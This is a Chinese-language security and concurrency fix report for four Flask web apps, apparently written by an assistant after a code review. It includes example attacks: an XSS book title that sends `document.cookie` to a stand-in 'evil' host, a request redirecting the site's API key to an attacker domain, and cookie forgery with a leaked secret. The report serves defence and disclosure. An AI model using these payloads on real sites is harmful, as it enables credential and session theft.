# A 组（安全）与 B 组（架构与并发）修复报告

> 对象：`opliterature-deploy` 仓库（novel-reader / tag-battle / story-relay / ai-qa-assistant 四个 Flask 应用 + nginx + systemd）
> 范围：首轮代码审查中编号 A1–A9（安全 9 条）、B10–B17（架构与并发 8 个修复单元）
> 结论：**全部落地，103 项自动化用例全绿，8 个 Python 文件语法校验通过，现有 16 部作品的封面渲染实测零误杀。改动尚未 commit。**

---

## 一、总览

| | 改前 | 改后 |
|---|---|---|
| 有默认口令/默认密钥的应用 | 3 个（tag-battle 后台 `admin`、tag-battle cookie 密钥仓库公开、story-relay 种子 `demo123`） | 0 个（全部无默认值，未配即关闭） |
| 仓库里的生产凭据文件 | 4 个（含全站 session 签名密钥、账号表） | 0 个跟踪（文件保留在磁盘，仅移出 git） |
| 玩家/用户身份凭据来源 | 请求体里的明文 id（可冒充） | 服务端 session cookie |
| 多进程运行是否安全 | 否（内存态 + 整文件覆盖，加 worker 必丢数据） | 是（story-relay / ai-qa 可 `-w 4`） |
| 登录暴力破解防护 | 无 | 应用层 10 次 / 5 分钟 + nginx 层 10 次 / 分钟 |
| 崩溃/断电时账号表完整 | 否（半截 JSON 即全站 500） | 是（tmp + fsync + rename） |
| 未捕获异常时的日志 | novel-reader 写无轮转文件、story-relay 完全不记 | 统一 journal / 按天轮转 + errorhandler |

diff：`16 files changed, 1353 insertions(+), 389 deletions(-)`，另有 9 个文件从索引移除、4 个新文件（3 个 unit + 1 个 nginx limit 配置）。

---

## 二、A 组：安全（9 项）

### A1 · ai-qa `/api/chat` 允许请求体覆盖上游配置

**问题**：`opt/ai-qa-assistant/app.py` 原来三行

```python
api_key  = (data.get("api_key")  or "").strip() or OPENAI_API_KEY
base_url = (data.get("base_url") or "").strip() or OPENAI_BASE_URL
model    = (data.get("model")    or "").strip() or OPENAI_MODEL
```

**攻击后果**：任何人 `POST /qa/api/chat` 带 `{"message":"hi","base_url":"https://attacker.tld/v1"}` 且**不传 api_key**，服务端就会用站点自己的 `OPENAI_API_KEY` 去请求攻击者的域名——密钥以 `Authorization: Bearer sk-...` 直接送上门。同时 `base_url` 可指向 `http://127.0.0.1:8086/...` 等内网地址，构成 SSRF。

**改法**：三行改为直接取常量（`app.py:818-823`），请求体里这三个字段彻底不再被读取。

**实际使用差异**
- 改前：站点 API key 一旦被某个注册用户拿到，就是无限量的上游花费（DeepSeek 账单由站长承担），且可探测内网端口。
- 改后：前端/脚本无论传什么都无效，上游配置只由 `/etc/op-secrets/ai-qa-assistant.env` 决定。
- 对正常用户：**零影响**。前端 `templates/index.html` 从来不传这三个字段。

---

### A2 · tag-battle 的 cookie 签名密钥与后台口令是仓库里的公开常量

**问题**：`opt/tag-battle/app.py`

```python
app.secret_key = os.environ.get("SECRET_KEY", "tag-battle-dev-secret")
ADMIN_PASSWORD = os.environ.get("ADMIN_PASSWORD", "admin")
...
if pw == ADMIN_PASSWORD:      # 明文比较、非常数时间
```

**攻击后果**：`"tag-battle-dev-secret"` 就写在公开仓库里，任何人可以本地用 Flask 的签名算法伪造一个 `tagbattle_session` cookie，内容 `{"admin": true}`，直接进 `/admin` 后台——**完全不需要知道口令**。默认口令 `admin` 只是第二道同样失效的门。

**改法**
- `app.py:36-39`：`_SECRET` 无默认值，环境变量为空则 `secrets.token_hex(32)`（每次启动随机）。
- `app.py:47`：新增 `ADMIN_PASSWORD_HASH`（werkzeug `pbkdf2:sha256` 哈希），`ADMIN_PASSWORD` 默认值改为**空字符串**——两者都没配时后台登录一律拒绝。
- `app.py:351 def _admin_password_ok(pw)`：优先 `check_password_hash`，退化到 `secrets.compare_digest`（常数时间）。
- `app.py:326-340`：同一 IP 连续失败 5 次锁 5 分钟，返回 429。

**实际使用差异**
- 改前：后台等于没有门。
- 改后：**部署时必须生成 `ADMIN_PASSWORD_HASH` 写进 `/etc/op-secrets/tag-battle.env`，否则后台打不开**（这是刻意的安全默认，见第七节）。已进后台的会话在重启后失效（密钥随机）。
- 玩家侧无影响；`/`、`/single`、`/multi`、`/play` 全部照常。

---

### A3 · story-relay 用 `debug=True` 绑在 `0.0.0.0`

**问题**：`opt/story-relay/app.py:1275-1278`

```python
if __name__ == "__main__":
    init_db()
    PORT = int(os.environ.get("PORT", 8083))
    app.run(host="0.0.0.0", port=PORT, debug=True)
```

**攻击后果**：两重暴露。① debug 模式会返回带交互式调试器的错误页（可执行任意 Python）；② 绑 `0.0.0.0` 意味着**绕过 nginx 直接访问 8088 端口**，nginx 上的全部限制（限流、安全头、只放行 HTTPS）都失效。

**改法**：`app.py:1466-1474`——`debug=False`，`HOST` 默认 `"127.0.0.1"`，`PORT` 默认 `8088`（原来 8083 与 nginx 反代的 8088 不一致，漏配环境变量就 502）。

**实际使用差异**：外网不再能直连 `:8088`，只能走 `https://www.opliterature.com/storyrelay/`。若有人收藏了带端口的旧链接，会连不上（预期行为）。

---

### A4 · tag-battle 的玩家身份就是请求体里的一个字符串

**问题**：8 条房间接口全部这样取身份

```python
pid = data.get("player")            # 或 request.args.get("player")
if not any(p["id"] == pid for p in room["players"]): abort(...)
```

`pid` 是 `uuid.uuid4().hex[:8]`，会出现在 `/state` 的响应里，也出现在 URL query 上。

**攻击后果**：拿到任意一个玩家的 8 位 id（同房间任何人从 `/state` 就能看到全部玩家的 id），就能：读他的房间、替他投票、以房主身份开局/重开/踢掉所有人。

**改法**（`opt/tag-battle/app.py`）
- `app.py:846 def _resolve_player(code, room, data=None)`：**只认 `session["room_players"][code]`**，docstring 明确写「刻意不接受请求体或 query 里的 player 作为身份来源」。
- `_bind_player()` 只在 `create` / `join` 时写入；`leave` 时清除。
- 房间内所有路由（state/start/restart/pick/confirm/leave/kick）统一走 `_resolve_player`。

**施工中的自查**：第一版我留了一个「兼容旧前端」分支，允许「请求体里的 pid 如果确实在 players 里就自动绑定」——冒烟测试立刻暴露出它把整个修复绕过了（第三方无会话读状态返回 200）。已删除该分支。这是本次唯一一次「修完之后测试发现修错了」的记录。

**实际使用差异**
- 改前：同房间任意玩家可以踢掉房主。
- 改后：身份跟着浏览器 cookie 走。**换浏览器 / 清 cookie / 用无痕窗口 → 需要重新加入房间**，否则接口返回 403「房间身份已失效，请重新加入房间」。旧前端继续传 `player` 参数会被忽略，不影响功能。

---

### A5 · novel-reader 前端把服务端数据直接插进 `innerHTML`

**问题**：`opt/novel-reader/assets/app.js` 书架卡片

```js
`<div class="book-card" onclick="Reader.goDetail('${w.id}')">
   <div class="book-cover book-cover--${w.id}"${coverStyle(w)}>
   <div class="t">${w.title}</div>
   <div class="a">${w.author}</div>`
```

以及详情页标签 `D.meta.split(' · ').map(t => `<span class="tag">${t}</span>`)`、目录章节名、章节目录抽屉。同一个文件里评论区却正确用了 `escapeHtml`（62 处调用）——**说明转义是零散补的，书架/详情这一层从来没补**。

**攻击后果**：作品可由 certified 作者创建、书名/笔名/标签/章节名全由作者自己填，服务端不做 HTML 净化。一位作者把书名写成 `<img src=x onerror=fetch('//evil/'+document.cookie)>`，**所有打开书架的访客**都会执行。

**改法**：在 `coverStyle` 之前建立统一出口，所有模板字符串一律走它们（`app.js:136-176`）

| 工具 | 作用 |
|---|---|
| `html(s)` | `escapeHtml` 的别名，插文本 |
| `attr(s)` | `escapeAttr` 的别名，插属性 |
| `cssIdent(s)` | `[^A-Za-z0-9_-]` 全部替换成 `_`，截 64 位，用于拼 class 名 |
| `safeUrl(u)` | 只放行 `data:image/*`、`https://`、`/assets/`，且拒绝引号/反斜杠/空白 |
| `safeBgCss(css)` | 长度 ≤400、不含 `; " ' < > \`、不含 `url(`/`expression`/`javascript:`/`@import`、必须匹配 `^[a-zA-Z0-9#%.,()\s/-]+$` |

覆盖点：书架卡片、详情头、详情标签、目录列表、目录抽屉、阅读器顶栏封面、个人主页封面（`pfCoverStyle` 原来只 `replace(/"/g,'%22')`，单引号可以闭合 `url('...')`）、`pfCoverHtml` 的 class 名。

**实际使用差异**
- 改前：一个恶意书名即可 XSS 全站读者。
- 改后：<img src=x onerror=alert(1)> 渲染成字面文本。
- **现网零误杀**：拿 `assets/novel-data.js` 里真实 16 部作品跑了一遍，`works=16 rejected=0` —— 现有封面的 `cover.image` / `cover.css` 全部通过白名单。
- 一处可见变化：中文 id（`imp-夏之妖-改`）的 class 名后缀会变成 `imp-___-_`。封面实际由 inline style 提供，**显示不变**；但如果日后有人写了 `.book-cover--imp-夏之妖-改 { ... }` 这种 CSS 选择器，将不再匹配（目前仓库里没有这种写法）。

---

### A6 · 生产凭据被 git 跟踪

**问题**：`git ls-files` 确证 4 个

| 文件 | 内容 | 危害 |
|---|---|---|
| `opt/novel-reader/.secret_key` | `8c6ebe4e...1a7b`（64 位） | **全站 session 签名密钥**：可伪造任何人的登录态，包括 admin |
| `var/lib/novel-reader/accounts.json` | 22 个真实账号、scrypt 哈希、角色、笔名、协议签署时间 | 账号枚举 + 离线爆破目标 |
| `opt/ai-qa-assistant/access.json` | 访问模式与操作人 | 配置泄漏 |
| `opt/novel-reader/shared_data.json` | `{"edit":{},"userWorks":[]}` | 无实质内容，但属运行态 |

`.gitignore` 里其实写了 `opt/novel-reader/.secret_key`，但文件是在写进 gitignore **之前**就已 `git add`，gitignore 对已跟踪文件无效。另外 `.gitignore` 缺 `.env`、`*.db`、`accounts.json`、`logs/`。

**改法**
- `git rm --cached` 移出 9 个文件（上述 4 个 + 5 个 `_*test*` 测试脚本），**磁盘上的文件全部保留**。
- `.gitignore` 重写为 39 行，补齐 `.env` / `.env.*` / `!.env.example`、`var/lib/novel-reader/*.json`、`opt/ai-qa-assistant/access.json`、`contexts.json(.corrupt/.lock)`、`opt/*/*.db(-wal/-shm)`、`opt/*/.sr_secret`、`data/`、`logs/`、`opt/*/logs/`、`opt/*/server.log`、`opt/*/static/uploads/`、`_*.py`、`_*test*.*`、`_tmp_test/`、`.workbuddy/`。
- 代码侧配合：`_load_secret()` 改为**优先读 `NOVEL_SECRET` 环境变量**（`app.py:423-430`），因为磁盘上那份 `.secret_key` 的内容已经进过公开仓库，等于已泄露。

**实际使用差异 / 必须做的事**
- 改后 git 里不再有这些文件，但**历史提交里仍然有**（`git rm --cached` 不会改写历史）。
- 所以 `.secret_key` 必须视为已泄露：部署时给 novel-reader 设一个新的 `NOVEL_SECRET`，全站用户重新登录一次。
- 历史重写（`filter-repo`）本次**未做**，因为它会让所有克隆/fork 失效，需要你单独决定。

---

### A7 · story-relay 的管理员靠「id=1」和「demo/demo123」

**问题**：`opt/story-relay/app.py`

```python
db.execute("UPDATE users SET is_admin = 1 WHERE id = 1")   # 每次启动都执行
...
def seed(db):
    for u in (("demo", ...), ("lin", ...), ("yuki", ...)):
        password=generate_password_hash("demo123")
```

**攻击后果**：种子用户 demo 就是 id=1，于是**公网上留了三个口令为 `demo123` 的账号，其中一个是管理员**。更糟的是这条 `UPDATE` 每次启动都跑：管理员账号被删掉后，下一个注册进来的人（拿到 id=1）自动成为管理员。

**改法**
- `app.py:170-175`：改成「只有当库里**还没有任何** `is_admin=1` 的用户时」才授予，且不再写死 id。
- `app.py:1426 def seed(db)`：演示账号口令改为 `secrets.token_hex(16)` 随机，可用 `STORYRELAY_SEED_PASSWORD` 显式指定。

**实际使用差异**
- 改前：`demo/demo123` 可登录且是管理员（README 里就这么写的）。
- 改后：**`demo123` 失效**。新部署的种子账号口令是随机的、只打在启动日志里；已有库不受影响（种子只在空库时执行）。README 里关于 demo 账号的说明需要相应理解为「仅供本地体验」。

---

### A8 · ai-qa `/health` 泄漏上游配置

**问题**：`/health` 无鉴权，返回 `model` / `base_url` / 藏书数量 / 链接书数量 / `context.stats()`（用户数、文件大小）。

**改法**：`app.py:783 def health()` 只回 `{"status": "ok", "service": "ai-qa-assistant"}`。

**实际使用差异**：前端状态栏原来是 `["服务在线 · " + d.model]`，现在固定显示「服务在线」——`templates/index.html` 已同步改，不影响功能。运维侧探活照旧（`curl /qa/health`）。

---

### A9 · 全站登录/注册无任何速率限制

**问题**：四个应用的 `register` / `login` 都是裸接口。`scrypt` / `pbkdf2` 哈希成本高，登录接口本身就能当 CPU 放大器用。

**改法**（每个应用独立实现，风格统一）

| 应用 | 限制 | 键 |
|---|---|---|
| novel-reader `app.py:44-59` | 5 分钟 10 次 | 注册按 IP；登录按 `用户名@IP`，成功即清零 |
| tag-battle `app.py:326-340` 等 | 5 分钟 10 次 | 注册按 IP；登录按 `用户名@IP`；后台登录另加 5 次 / 5 分钟锁定 |
| story-relay `app.py:96-111` | 5 分钟 10 次 | 注册 / 登录 / 主站换 token 各自计 |
| ai-qa `app.py:198 def _rate_limited()` | 每分钟 6 次提问 | 按**账号**而非 IP（同域 NAT 会误伤，要保护的是单账号上游花费） |
| nginx `etc/nginx/conf.d/op-limit.conf` | `10r/m`，`burst=5 nodelay` | 只挂 `location = /api/login` 与 `= /api/register` |

`limit_req_status 429` 而不是 503，让前端能区分「操作太快」和「服务挂了」。

**实际使用差异**
- 正常用户（一天登录一两次）完全感觉不到。
- 连续输错密码 10 次 → 429「尝试次数过多，请 X 分钟后再试」，需要等 5 分钟。
- 同一办公室/学校出口 IP 下多人同时注册可能撞限流（这是 nginx 层按 IP 的固有代价，故应用层登录键带上了用户名）。

---

## 三、B 组：架构与并发（8 个修复单元）

### B10 · novel-reader 的账号表写入不是原子的

**问题**：`opt/novel-reader/app.py` 原 `save_accounts()`

```python
with open(ACCOUNTS_FILE, "w") as f:
    json.dump(acc, f, ensure_ascii=False, indent=2)
```

**后果**：写到一半进程被杀 / 断电 / 磁盘满 → `accounts.json` 变成半截 JSON → 下一次 `load_accounts()` 抛 `JSONDecodeError` → **全站所有需要登录的接口 500**（而且此时连管理员都登不进去修）。触发点很常见：改角色、改笔名、签署协议、注册。

**改法**：`app.py:484-496`——tmp 文件 → `json.dump` → `flush()` → `os.fsync()` → `os.replace()` → `chmod 600`。`os.replace` 在同分区上是原子的，读者要么看到旧文件要么看到新文件。

**实际使用差异**：从「一次意外断电可能让全站登录瘫痪、且只能手改服务器上的 JSON」变成「最坏情况是丢掉最后一次操作」。

---

### B11 · tag-battle 的房间/对局是裸的内存字典

**问题**：`games = {}` / `rooms = {}`，全文件**没有 import threading，一把锁都没有**；`_room_tick()` 由客户端的 GET `/state` 推进；房间只在最后一人离开时才 `pop`；`games` 全文件无 `pop`。

**后果**：三个真实故障
1. 两人同一瞬间投票/确认，`_room_tick` 用同一个 snapshot 各算一次 → 同一回合可能双计票、状态撕裂。
2. 房间永不回收，`games` 只增不减 → 只跑不重启的进程内存单调上涨。
3. 投票中途加入的人会让 `all_confirmed` 永远为假 → 每回合都拖满 30 秒。

**改法**（`opt/tag-battle/app.py`）
- `app.py:167 _ROOM_LOCK = threading.RLock()`，房间与单人对局的**所有**读改写都进锁。
- `app.py:171-174`：`ROOM_IDLE_TTL`（默认 6h）、`ROOM_MAX_MEMBERS`（默认 12）、`GAME_IDLE_TTL`（默认 6h）、`GAME_MAX`（默认 500）。
- `app.py:804 def _sweep_rooms()` / `_sweep_games()` / `_touch()`：每次进锁先清扫过期项。
- `room_join` 新增两条校验：`phase != "lobby"` → 409「游戏已经开始，等这一局结束后再加入」；人数达上限 → 409「房间人数已满（最多 12 人）」。
- `_gen_code()` 加 200 次重试上限（原来是理论上的死循环）。

**实际使用差异**
- 房间里最多 12 人；**开局之后就不能再加入**（这是修「每回合拖满 30 秒」的直接代价——想加入的人需要等下一局）。
- 空房间 6 小时后自动消失，房间号可被复用。
- **重启仍然丢局**：本次没做持久化，因为房间是纯瞬态玩法，落库的成本（每次投票写 SQLite）远大于收益。这是有意的取舍，不是漏修。

---

### B12 · story-relay 的建表只在 `__main__` 里跑

**问题**：`init_db()` 的唯一调用点原来是 `if __name__ == "__main__":`。换成 `gunicorn app:app` 或任何 WSGI 入口，表根本不会建，第一个请求就 `no such table`，而且 `is_admin` 那条也没人跑。

**改法**：`app.py:1466` 模块级 `init_db()`（docstring 说明原因）。tag-battle 本来就是模块级，两个服务此前不一致。

**实际使用差异**：可以按 README 推荐的方式用 gunicorn / uWSGI 起了。反过来说，**现在 import 这个模块就会写数据库**——迁移脚本/离线工具 import 它时要注意。

---

### B13 · ai-qa 的对话上下文在多进程下会丢

**问题**：`context_store.py` 原实现是「`self._users = {}` 进程内字典 + 每次改动整文件重写」。`gunicorn -w 4` 时四个 worker 各持一份副本，A worker 写完后 B worker 下一次写会用自己那份旧副本覆盖 → **用户的对话凭空消失**。所以 README 才被迫写 `-w 1`。

**改法**（`opt/ai-qa-assistant/context_store.py` 整文件重写，162 → 284 行）
- `context_store.py:53 class _FileLock`：跨进程 + 跨线程排他锁，POSIX 用 `fcntl.flock`，Windows 用 `msvcrt.locking`，锁文件打不开时降级为仅线程锁（不会让服务起不来）。
- 「文件即真相」：`_current()` 靠 mtime 判断是否需要重读，`_save()` 用 tmp + `os.replace` + `chmod 600`。永远不信任内存里的过期副本。
- `context_store.py:190 def _purge_expired(self, users=None)`：**改为 `append()` 里也调用**——原来只在启动时 `_load()` 里跑一次，所以「闲置 7 天自动清空」在运行期永远不生效，跟页面上的承诺不符。
- `append()` 里新增 `html` 字段截断（`msg_chars * 3`），原来富文本原样入库。

**实际使用差异**
- `README.md` 的 `gunicorn -w 1` 改成 `-w 4`。
- 用户侧唯一可感变化：闲置 7 天的对话**真的**会消失（之前是只增不减）。
- 实测：8 线程各写 5 条、6 个独立进程各写 20 条，**文件里一条不丢**（改前多进程必丢）。

---

### B14 · 每个请求都同步打一次主站 `/api/me`

**问题**：story-relay `main_site_username()` 把整个 `Cookie` 头转发给 `http://127.0.0.1:8086/api/me`，`timeout=3`，异常静默返回 `None`；ai-qa 版本 `timeout=4`，异常静默当未登录。`g` 只在一个请求内有效，所以**每个带主站 cookie 的请求都要新建一次连接**。一次页面加载会并发十几个 API = 十几次串行往返，主站一抖动全站被降级成游客。

**改法**
- `opt/story-relay/app.py:74-76`：`MAIN_CACHE_TTL`（默认 60s）、`_MAIN_CACHE`、`_MAIN_CACHE_LOCK`。
- `app.py:446-466`：按**完整 Cookie 头**做缓存（键不跨用户），主站异常时**不写缓存**（避免把一次故障放大成一个 TTL 窗口），超 2000 键清空。
- `opt/ai-qa-assistant/app.py:101-123`：主站 5xx / 超时返回 `{"username": None, "role": None, "down": True}` 而不再假装「未登录」；`app.py:151` 遇到 `down` 直接回「登录服务（主站）暂时不可用，请稍后再试」。

**实际使用差异**
- 页面加载时主站请求从「每个 API 一次」降到「每分钟一次（按 cookie 身份）」，卡顿明显减少。
- 主站重启的几秒窗口里，用户看到的是**「登录服务暂时不可用」**而不是莫名其妙变成游客/被拒。这是有意让故障可见，而不是静默降级。

---

### B15 · SQLite 没有 WAL、没有 busy_timeout

**问题**：story-relay 的 `get_db()` 只有 `PRAGMA foreign_keys = ON`；tag-battle 的 `get_db()` **一个 PRAGMA 都没有**。默认 journal 模式下，只要有一个写事务在跑，其他写会在 5 秒后抛 `database is locked` → 500。

**改法**
- 两个服务统一：`sqlite3.connect(..., timeout=DB_TIMEOUT)`（默认 10 秒）+ `PRAGMA busy_timeout` + `PRAGMA journal_mode = WAL` + `PRAGMA synchronous = NORMAL`（tag-battle `app.py:209`）。
- tag-battle 的 PRAGMA 设置包了 try/except，只记 debug——只读介质上不该让服务起不来。

**实际使用差异**：接龙两人同时发节点、tag-battle 两人同时注册，不再偶发 500。WAL 会额外生成 `-wal` / `-shm` 两个文件，已加进 `.gitignore`。

---

### B16 · story-relay 的「编辑 / 删除节点」是 check-then-act

**问题**：原逻辑是「先 COUNT 一下子节点判断有没有他人续写，再 UPDATE/DELETE」。两条请求并发时都能通过检查，然后一起写 → **删掉别人的续写链**（`nodes` 的外键是 `ON DELETE CASCADE`，删父节点会连带删掉整棵子树）。

**改法**：把判断写进 SQL 的 `WHERE`，用 `rowcount` 判定。
- 编辑（`api_edit_node`）：`UPDATE nodes SET ... WHERE id=? AND author_id=? AND NOT EXISTS (WITH RECURSIVE sub(...) ... SELECT 1 FROM sub WHERE author_id != ?)`。
- 删除（`api_delete_node`）：`DELETE FROM nodes WHERE id=? AND author_id=? AND NOT EXISTS (SELECT 1 FROM nodes WHERE parent_id=?)`；`rowcount == 0` 时再 COUNT 区分「有他人续写（409）」和「分支已不存在（404）」。

**实际使用差异**：作者在自己的分支被他人接续之后，**编辑和删除都会得到明确拒绝**（409「该分支下已有其他人的续写，不能再编辑」/「该分支下还有 N 条续写，无法删除」），而不是「有时能删、有时删掉别人的」。这对作者是可感的行为变化，也是唯一正确的语义。

---

### B17 · story-relay 的「完结」是个装饰

**问题**：`api_add_node` 只 `SELECT id FROM stories`，**从不读 `status`**；`api_finish_story` 是纯 toggle（点两次又变回未完结）。

**改法**
- `api_add_node`：`SELECT id, status`，`status == "finished"` → 409「该接龙已完结，不能再续写」。
- `api_finish_story`：支持请求体 `{"status": "ongoing"|"finished"}` 显式指定；不传仍按 toggle（兼容旧前端）但注释写明了 toggle 的问题。

**实际使用差异**：标为完结的接龙现在真的锁住了，作者点「完结」是个不可逆的显式动作（前端如果传 status 的话）。旧前端不传 status 时仍可来回切——这是兼容期的遗留，建议后续把前端改成传显式值。

---

## 四、顺带修的（不在 A/B，但施工中必须动）

| 项 | 位置 | 为什么必须动 |
|---|---|---|
| 日志目录不可写时不再崩进程 | `opt/tag-battle/logutil.py:44-62` | 冒烟测试直接卡死在这：`os.makedirs(logs)` 抛 `PermissionError`，**import 阶段就崩**，整个服务起不来。改为 `try/except OSError`，降级为仅控制台并打印一行提示 |
| `python-dotenv` 缺失时不崩 | `opt/ai-qa-assistant/app.py` import 段 | 同上，`ImportError` 会让服务起不来。改为 try/except + 空函数兜底 |
| 锁文件不可写时降级 | `opt/ai-qa-assistant/context_store.py` `_FileLock.__enter__` | 只读挂载/权限不足时原来整个服务 import 失败 |
| 请求体大小上限 | `opt/ai-qa-assistant/app.py:45` | nginx 是 `client_max_body_size 50m`（为封面上传设的），问答接口原来没有上限，50MB JSON 会先被完整读进内存。改为 `MAX_CONTENT_LENGTH` 默认 1MB |
| 日志改 journal | `etc/systemd/system/novel-reader.service` | 原来 `StandardOutput=append:/opt/novel-reader/server.log` 且无 logrotate，会无限增长 |
| unit 端口描述纠错 | 同上 | `Description` 写 8082，实际 8086 |
| 补 3 个缺失的 unit | `etc/systemd/system/{story-relay,tag-battle,ai-qa-assistant}.service` | 三个服务线上有 unit，但仓库里没有 → **无法从仓库重建服务器** |
| unit 沙箱加固 | 5 个 unit | `NoNewPrivileges` / `PrivateTmp` / `ProtectSystem=full` / `ProtectHome` / `EnvironmentFile=` |
| nginx 安全头 | `etc/nginx/sites-available/novel-reader` | 补 `X-Content-Type-Options`、`X-Frame-Options`、`Referrer-Policy`、HSTS、CSP（CSP 故意不锁内联脚本，避免打断现有页面） |
| deploy.sh 排除测试文件 | `opt/tag-battle/deploy.sh` | `tar` 原来会把 `_roomtest.py` 打进生产包，**那个脚本会改写模块全局 DB 并重建库** |
| README / .env.example 纠偏 | 根 README、ai-qa README、tag-battle README | 端口 5000 与 nginx 5077/8087 不一致（漏配即 502）、TTL 30 vs 代码 7、gunicorn `-w 1` 已可改 `-w 4` |

---

## 五、对实际使用的影响（按角色）

### 读者（novel-reader）
| | 改前 | 改后 |
|---|---|---|
| 看书、听书、评分、评论 | 正常 | 正常，无变化 |
| 遇到恶意书名的作品 | 可能被执行任意脚本 | 只显示为文字 |
| 连续输错密码 | 无限重试 | 10 次后等 5 分钟 |
| 封面显示 | — | 16 部现有作品实测零变化 |

### 作者
| | 改前 | 改后 |
|---|---|---|
| 申请笔名 | 可以与别人重名 → 两人互改作品 | 重名被拒（409「笔名「X」已被账号 Y 占用」） |
| 作品 id | 含 `\` `:` `*` 等字符也能保存 | 非法字符/Windows 设备名（CON、NUL…）被拒；中文 id 不受影响 |
| 断电/崩溃 | 可能丢整张账号表（全站登录瘫痪） | 最多丢最后一次操作 |

### 站长 / 管理员
| | 改前 | 改后 |
|---|---|---|
| tag-battle 后台 | 无密码可进（密钥公开可伪造） | **必须先配 `ADMIN_PASSWORD_HASH`**，否则进不去 |
| story-relay 管理员 | `demo/demo123` 公网可登且是管理员 | 口令随机，只在空库首次启动时生成 |
| 全站 session | 密钥在公开仓库里，随时可被伪造 | 换新密钥，所有人重新登录一次 |
| 主站重启窗口 | 用户静默变游客 | 显式提示「登录服务暂时不可用」 |
| tag-battle 房间 | 永不清理、内存只增 | 6 小时回收，上限 12 人 |

### 玩家（tag-battle / story-relay）
| | 改前 | 改后 |
|---|---|---|
| 房间身份 | 知道对方 id 就能冒充、踢人 | 绑 cookie；**换浏览器要重新加入** |
| 中途加入 | 可以，且会拖慢每一回合 | 开局后 409「等这一局结束后再加入」 |
| 已完结的接龙 | 照样能续写 | 409「该接龙已完结，不能再续写」 |
| 自己分支被别人续写后 | 可能删掉别人的续写 | 明确拒绝（409） |

### AI 问答（ai-qa）
| | 改前 | 改后 |
|---|---|---|
| 提问长度 | 无上限（可到 50MB） | 2000 字，超出 413「请精简后再发」 |
| 提问频率 | 无限制 | 每分钟 6 次，超出 429 并告知还需等几秒 |
| 上游偶发失败 | 提问被记入上下文且不删除 → 重试几次后被「上下文已满」永久锁死 | 只有成功拿到回答才记入，失败不留痕 |
| 状态栏 | 显示模型名 | 只显示「服务在线」 |
| 多 worker 部署 | 对话会互相覆盖 | 可以 `-w 4` |
| 对话闲置 | 永不真正过期 | 7 天后清空（与页面承诺一致了） |

### 部署者
| | 改前 | 改后 |
|---|---|---|
| 能否从仓库重建服务器 | 不能（3 个 unit 缺失） | 能（5 个 unit 齐） |
| 端口 | 三个应用的默认端口与 nginx 不一致，漏配 .env 就 502 | 默认值与 nginx 逐一对应 |
| tag-battle 发包 | 会把 `_roomtest.py` 一起发上去 | 已排除 |
| 凭据 | 仓库里带着真密钥 | 走 `/etc/op-secrets/<service>.env` |

---

## 六、验证记录

```
novel-reader   33 passed, 0 failed     exit 0
tag-battle     24 passed, 0 failed     exit 0
story-relay    26 passed, 0 failed     exit 0
ai-qa          20 passed, 0 failed     exit 0
---------------------------------------------
合计          103 passed, 0 failed
```

覆盖到的高价值断言（举几例）
- 第三方（已登录但不在房间）读状态 / 伪造踢人 / 伪造投票，**全部 403**；房间成员读自己房间 200。
- 未配后台口令时 `/admin/login` 拒绝；配了明文口令后常数时间登录成功；连续失败第 6 次 429。
- story-relay：有他人续写时编辑 403、删除 409；完结后新建节点 409；过期 token 被删且视为未登录；`expires_at` 为 NULL 的老 token 仍可用。
- ai-qa：源码中不再出现 `data.get("api_key")` / `base_url` / `model`；`/health` 不含 model；跨站清空 403；主站宕机识别为 `down`。
- novel-reader：`_safe_id` 7 组合法（含中文 id、96 字符边界）+ 21 组非法全通过；账号表原子写不留 `.tmp` 残留。
- 前端：真实 `novel-data.js` 16 部作品封面白名单 **0 拒绝**。

另外 `ast.parse` 覆盖 8 个 Python 文件全 OK，`node --check` 覆盖 `app.js` OK。

---

## 七、部署时必须做的事（否则会出现「功能没了」）

改动大量依赖环境变量，请务必先建 `/etc/op-secrets/` 下的文件。缺任何一个的表现已经写在括号里。

**`/etc/op-secrets/novel-reader.env`**
```
NOVEL_SECRET=<新生成的 64 位随机串>     # 不换也行，但旧值已进过公开仓库，等于已泄露
```

**`/etc/op-secrets/tag-battle.env`**
```
SECRET_KEY=<随机串>                     # 不配则每次重启所有人掉登录
ADMIN_PASSWORD_HASH=pbkdf2:sha256:...    # 【必配】不配则 /admin 登录一律拒绝
COOKIE_SECURE=1
```
生成哈希：
```bash
python3 -c "from werkzeug.security import generate_password_hash as g; print(g('你的后台口令'))"
```

**`/etc/op-secrets/story-relay.env`**
```
SR_SECRET=<随机串>                      # 不配则回落到 .sr_secret 文件；文件也不可写则每次重启掉登录
PORT=8088
```
注意：`SR_TOKEN_TTL_DAYS` 默认 30，**老 token（`expires_at IS NULL`）不受影响**，不会强制所有人重新登录。

**`/etc/op-secrets/ai-qa-assistant.env`**
```
PORT=5077                               # 【必配】填 5000 会让 /qa/ 整站 502
OPENAI_API_KEY=...
MAIN_SITE=http://127.0.0.1:8086
```

**上线顺序**
```bash
# 1. nginx：先确认 conf.d 被 include，再测试
nginx -t && systemctl reload nginx

# 2. 三个新 unit
cp etc/systemd/system/{story-relay,tag-battle,ai-qa-assistant}.service /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now story-relay tag-battle ai-qa-assistant

# 3. 验收
curl -s localhost:8086/            # novel-reader
curl -s localhost:8088/healthz     # story-relay
curl -s localhost:8087/api/health  # tag-battle
curl -s localhost:5077/health      # ai-qa
```

**提交**：所有改动目前都在工作区，**尚未 commit**。`git add -A` 需要写 `.git/index`，在沙箱里被拒（`Permission denied`），需要在你的终端里执行。

---

## 八、已知未修（本次范围外，供排期）

已在首轮审查里列出，本次**刻意不动**：

1. **novel-reader 仍是单进程 `app.run` + 一把全局 `threading.Lock`**（`app.py:1768`）。这不是漏改：`novel-data.js` 是全量重写，多进程下必然丢更新，所以 B10 只把单次写入做成原子的，没有引入多进程能力。要真正支持多 worker，得先把数据层换成 SQLite/Postgres。
2. **`/api/data` 全量下发 + `data_version()` 每次请求哈希全部正文**（1.5MB / 每访客每 10 秒）。这是 C/D 类性能问题，改动面大。
3. **评论一有新增就让全站轮询判定「数据变了」**，触发全量重拉。
4. **两个 `deploy.sh` 仍硬编码私钥路径、`root@`、`-o StrictHostKeyChecking=no`**（E 类）。
5. **`.secret_key` 仍留在 git 历史里**（本次只做 `rm --cached`）。
6. **没有 CSRF token 体系**，只做了 `Origin`/`Referer` 同源校验 + `SameSite=Lax`。
7. **tag-battle 房间不持久化**，重启丢局（有意的取舍）。
8. **没有 CSP 之外的 XSS 纵深**：novel-reader 服务端仍不净化 `title`/`author`，防线只有前端渲染层（已加固）。
